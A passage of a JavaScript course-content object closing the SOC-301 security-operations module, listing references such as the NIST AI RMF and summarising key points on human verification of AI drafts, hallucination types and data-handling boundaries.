      { label: 'NIST AI Risk Management Framework (AI RMF 1.0)', note: 'the authoritative risk frame your usage policy operationalizes' },
      { label: 'Vendor model/system documentation and your platform\'s data-handling terms (approved-platform list basis)', note: 'the data-boundary decisions cite the actual terms' },
    ],
    summary: {
      keyPoints: [
        'Delegation rule: AI drafts, humans verify per claim class (semantics, values, inferences), records label provenance.',
        'Hallucination taxonomy: fluent field-semantics errors, plausible command syntax, confident citations — fluency is not accuracy.',
        'Data boundaries are opsec: evidence pasted into unapproved services has left the investigation\'s control.',
        'Measured outcome: drafting compressed, verification unchanged — the tool amplifies expertise and cannot substitute for it.',
      ],
      next: 'You have completed SOC-301. The specialist electives (NET-401, CLOUD-401, DET-401, CTI-401) each deepen one axis of this course at professional depth.',
    },
  },
}
